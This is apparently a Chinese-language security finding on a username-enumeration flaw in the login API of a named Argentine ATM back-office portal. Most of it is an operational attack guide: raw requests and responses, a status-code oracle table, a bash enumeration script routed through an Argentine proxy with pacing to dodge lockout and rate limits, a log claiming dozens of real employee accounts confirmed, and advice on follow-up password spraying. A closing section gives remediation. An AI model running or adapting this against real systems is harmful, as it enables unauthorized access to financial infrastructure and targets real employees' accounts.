# RedLink ATM 运营台 /bo/security/v1/login 用户名枚举 + 账号状态 oracle（四态）

## 1. 前置条件

- 目标：`https://backoffice-atm.redlink.com.ar`（RedLink 公网 ATM 运营台/backoffice）
- 入口：`POST /bo/security/v1/login`，`Content-Type: application/json`
- 无需任何凭据；无验证码、无客户端证书；前置 `Server: istio-envoy`
- **出口必须为阿根廷 IP**（实测 `socks5h://127.0.0.1:17890`）；非 AR 出口容易拿到网关壳/风控页而非西语业务 JSON
- 只需一个固定的 dummy 口令即可判定用户名存在性，**不需要任何真实口令**
- 单请求耗时 160–270ms（个别时段 5–6s）；批量必须串行并留间隔

## 2. 四态判据表

| HTTP | 长度 | codigo | 含义 | 动作 |
|---|---|---|---|---|
| 404 | 72B | `USUARIO_NO_ENCONTRADO` | 用户名**不存在** | 从字典剔除 |
| 401 | 82B | `CREDENCIALES_INVALIDAS` | 用户名**存在**，口令错 | 收进有效账号集合 |
| 401 | 89B | `USUARIO_DEBE_RESETEAR_PASSWORD` | 用户名**存在**且该口令被服务端认作正确但已过期 | 存在性阳性对照；口令有效（转口令有效性议题） |
| 423 | 70B | `CUENTA_BLOQUEADA` | 该账号已被锁定 | 立即停手，换目标 |
| 200 | — | （登录成功体） | 口令命中 | 立即停止枚举，转业务测试 |
| 429 / 5xx / 验证码 | — | — | 触发风控 | 降低频率或换出口 |

三重特征（状态码 + 业务码 + Content-Length）同时校验，可在弱网/代理干扰下交叉验证；只认 `codigo` 单字段容易在代理伪造页上误判。

## 3. 最小定性（三发，约 1 分钟）

### 负控：不存在的用户名

```
POST /bo/security/v1/login HTTP/1.1
Host: backoffice-atm.redlink.com.ar
Content-Type: application/json
Accept: application/json, text/plain, */*
Origin: https://backoffice-atm.redlink.com.ar
Referer: https://backoffice-atm.redlink.com.ar/login

{"username":"zzqq_nonexist_9917","password":"WrongPass_a1"}
```

```
HTTP/1.1 404 Not Found
Content-Type: application/json
Content-Length: 72

{"codigo":"USUARIO_NO_ENCONTRADO","descripcion":"Usuario no encontrado"}
```

### 已存在用户名 + 错口令

同一请求体，仅换 username：

```
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Content-Length: 82

{"codigo":"CREDENCIALES_INVALIDAS","descripcion":"Usuario o contrasena invalidos"}
```

### 阳性对照：口令被判定正确但已过期

```
HTTP/1.1 401 Unauthorized
Content-Length: 89

{"codigo":"USUARIO_DEBE_RESETEAR_PASSWORD","descripcion":"Sus credenciales han expirado"}
```

第三种分支的意义：证明在**完全相同的通道与契约下**服务端会按"账号真实状态"返回不同业务码，从而反证前两态的差异不是网络抖动或随机错误，而是账号存在性二分。

## 4. 批量脚本

```bash
#!/bin/bash
# 用法: bash atm_bo_username_enum.sh users.txt
# users.txt: 每行一个候选用户名
HOST='https://backoffice-atm.redlink.com.ar'
EP="$HOST/bo/security/v1/login"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PROXY='socks5h://127.0.0.1:17890'   # 需为阿根廷出口；无需代理时置空
TMP=$(mktemp)

echo "user|http|bytes|codigo|verdict"
while IFS= read -r U; do
  [ -z "$U" ] && continue
  RES=$(curl -sS -x "$PROXY" --max-time 40 -A "$UA" \
    -o "$TMP" -w '%{http_code}|%{size_download}' \
    -H 'Content-Type: application/json' \
    -H 'Accept: application/json, text/plain, */*' \
    -H "Origin: $HOST" -H "Referer: $HOST/login" \
    --data "{\"username\":\"$U\",\"password\":\"WrongPass_a1\"}" "$EP")
  CODE=$(grep -oE '"codigo":"[A-Z_]+"' "$TMP" | head -1 | cut -d'"' -f4)
  case "$RES|$CODE" in
    404*'|USUARIO_NO_ENCONTRADO')          V='NOT_EXIST' ;;
    401*'|CREDENCIALES_INVALIDAS')         V='EXISTS' ;;
    401*'|USUARIO_DEBE_RESETEAR_PASSWORD') V='EXISTS_PWD_EXPIRED' ;;
    200*'|')                               V='HIT_CREDENTIAL' ;;
    *'|CUENTA_BLOQUEADA')                  V='LOCKED' ;;
    *)                                     V='UNKNOWN' ;;
  esac
  echo "$U|$RES|$CODE|$V"
  [ "$V" = 'HIT_CREDENTIAL' ] && { echo '!!! 口令命中，停止'; break; }
  [ "$V" = 'LOCKED' ] && { echo '!!! 账号锁定，停止'; break; }
  sleep 2.5
done < "$1"
rm -f "$TMP"
```

## 5. 为什么要读原始 API 而不是页面

前端 bundle（`app.<hash>.js`）的登录错误分支把 `CREDENCIALES_INVALIDAS` 与 `USUARIO_NO_ENCONTRADO` 归到同一条 UI 提示：

```js
if (i && i.data && i.data.codigo) switch (i.data.codigo) {
  case "CREDENCIALES_INVALIDAS":
  case "USUARIO_NO_ENCONTRADO":
    t.value = ["Usuario o contraseña incorrectos."]; ...
    break;
  case "CUENTA_BLOQUEADA":
    ...
}
```

即「UI 上不可见，API 上可区分」——这是本 oracle 的根因，也是浏览器里手工试会误判的原因。

## 6. 复验记录（2026-11-14，task#1 / finding#1625）

- 环境：ARTEX Windows 执行机 → `socks5h://127.0.0.1:17890`（阿根廷出口）→ `backoffice-atm.redlink.com.ar`
- 节奏：≥2.8s 错峰，每用户名 ≤1 发，共 50 发（含 6 发 TLS 抖动重试）
- 结果（同一 dummy 口令下 40 个新候选名）：**9×401/82B（存在）、21×404/72B（不存在）、1×401/89B（口令过期态）、0×423**
- 响应头 `server: istio-envoy`，`x-envoy-upstream-service-time: 160–270ms`；全程无 429、无验证码、无锁定触发
- 累计（含 2026-11-08 首轮）已确认 ≥35 个真实员工账号名可被匿名筛出
- 原始产物：`results.jsonl` + `matrix.md`（任务工作目录 `i58704/`）

> 具体员工账号名属个人信息，不在此留存；按第 7 节的命名规则重新生成候选即可复现同等命中率。

## 7. 枚举出来之后怎么用

- 有效账号集合只做**每账号 1 次**的定向口令尝试，且必须串行、留 ≥2.5s；服务端存在 `CUENTA_BLOQUEADA`（423/70B），多次失败会锁号，盲打没有收益。
- 用户名风格为「APELLIDO + 名首字母」（全大写、无分隔符，如 `MARTINEZA` 型），按组织命名规则生成字典远比通用 wordlist 有效。
- 同一类错误码设计常批量出现在同一厂商的其它后台（`codigo` + `descripcion` 的西语 JSON 结构是识别特征）。
- 与本条**不同**的另一议题：若已有一个真实口令，可用 `CREDENCIALES_INVALIDAS` vs `USUARIO_DEBE_RESETEAR_PASSWORD` 判定口令有效性（口令有效性 oracle）。本条不依赖任何口令，纯做账号名枚举。

## 8. 常见失败原因（假阴性/假阳性）

| 现象 | 原因 |
|---|---|
| 两种用户名都返回 404 且 body 是 HTML | 路径/方法变了，先确认 `POST /bo/security/v1/login` 仍为 JSON 端点 |
| 两种用户名都返回 401 | 后端升级后已统一错误码，oracle 失效 |
| 拿到代理/网关自造页（200 但内容不是 JSON） | 本机挂了代理，加 `--noproxy '*'` / 用 socks5h 直连，或 `requests(trust_env=False)` |
| 非 AR 出口拿到非标准报文 | 地理评分拦截，换阿根廷出口 |
| 400 / 415 | 缺 `Content-Type: application/json` 或 body 不是合法 JSON |
| 请求超时 | 早期单请求 5–6s，`--max-time` 至少给 30s，别并发 |
| 很快出现 CUENTA_BLOQUEADA | 同一用户名被重复尝试，必须换新名字或停手 |

## 9. 影响与定位

- 单独看是 low：只泄露「用户名是否存在」。
- 实际价值：把「姓名/工号字典」筛成真实运营账号集合，为低速定向口令喷洒提供精确目标；同时可探测组织内员工账号命名规律与人事规模（侧信道）。
- 修复：登录失败不区分「用户不存在」与「口令错误」与「口令过期」，统一状态码与业务码；对账号维度 + IP 维度计数限速；后台登录前置 WAF 与验证码。